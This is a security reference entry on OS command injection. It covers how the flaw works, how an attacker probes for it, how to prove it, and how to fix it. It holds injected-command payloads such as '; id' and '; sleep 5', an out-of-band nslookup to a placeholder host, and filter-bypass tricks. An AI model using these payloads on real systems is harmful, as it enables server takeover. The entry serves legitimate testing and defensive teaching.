# OS Command Injection

> **Summary:** User input reaches an operating-system shell, letting the attacker run arbitrary
> commands on the server. **OWASP:** A03 Injection · **CWE-78**. Often = full server takeover.

## What it is
When an app builds a shell command with user input (e.g. `ping <host>`, image conversion, PDF
tools, `git` wrappers), an attacker can append their own command using shell metacharacters.

## How it works (the mechanics)
Vulnerable code: `os.system("ping -c 1 " + userInput)`. With `userInput = 127.0.0.1; id`, the
shell runs **two** commands: the ping, then `id`. Shell metacharacters that chain commands:
`;` `|` `||` `&` `&&` `` ` ` `` `$(...)` and newlines (`%0a`).

Often **blind** — the command output isn't shown. You prove it by timing (`sleep 5`) or by
making the server call your OOB server (`nslookup YOUR-OOB`).

## How an attacker thinks
1. "Does this feature shell out?" (anything touching the filesystem, networking tools,
   conversions, archives, DNS, `exec`-style APIs.)
2. "Which separator works?" Try `;`, `|`, `&&`, `` ` ``, `$()`.
3. "Can I see output, or is it blind?" If blind → time-based, then OOB.
4. "Is there a filter?" Bypass with `${IFS}` for spaces, quotes/backslashes inside keywords,
   wildcards, hex/`printf` tricks.
5. "Escalate" — read files, add SSH keys, pull a reverse shell, pivot.

## How to find & prove it (every variant)
- **Active:** the *Command Injection Prober* workflow injects separators + delays and compares to
  a baseline timing.
- **Payloads:** `payloads/command-injection/payloads.txt` (separators, blind time-based, OOB,
  filter bypasses, Windows).
- **Prove it reliably:**
  - *Time-based:* `; sleep 5` adds ~5s vs baseline — repeat to rule out noise.
  - *OOB:* `; nslookup YOUR-OOB.oast.fun` → watch the DNS hit your interactsh server (also proves
    it even when outbound HTTP is filtered).
  - *Direct:* if output is reflected, `; id` shows `uid=...`.
- Test every separator and both *nix/Windows forms; a single blocked one doesn't mean safe.

## Impact & escalation
Arbitrary code execution as the web/app user → read secrets, pivot internally, install
backdoors, reverse shell, and often privilege-escalate to root. Among the highest-severity bugs.

## How to fix it (blue team)
1. **Don't call a shell with user input.** Use language APIs that take an **argument array**
   (`execFile`, `subprocess.run([...], shell=False)`) so input is never parsed by a shell.
2. **Allow-list** acceptable values (e.g. validate a hostname strictly) rather than trying to
   blocklist metacharacters.
3. **Avoid shelling out entirely** where a library exists (use an HTTP client, an image library,
   etc., not `curl`/`convert` via the shell).
4. **Least privilege** + sandboxing/containers to limit blast radius.

## References
- OWASP Command Injection: https://owasp.org/www-community/attacks/Command_Injection
- PortSwigger OS command injection: https://portswigger.net/web-security/os-command-injection
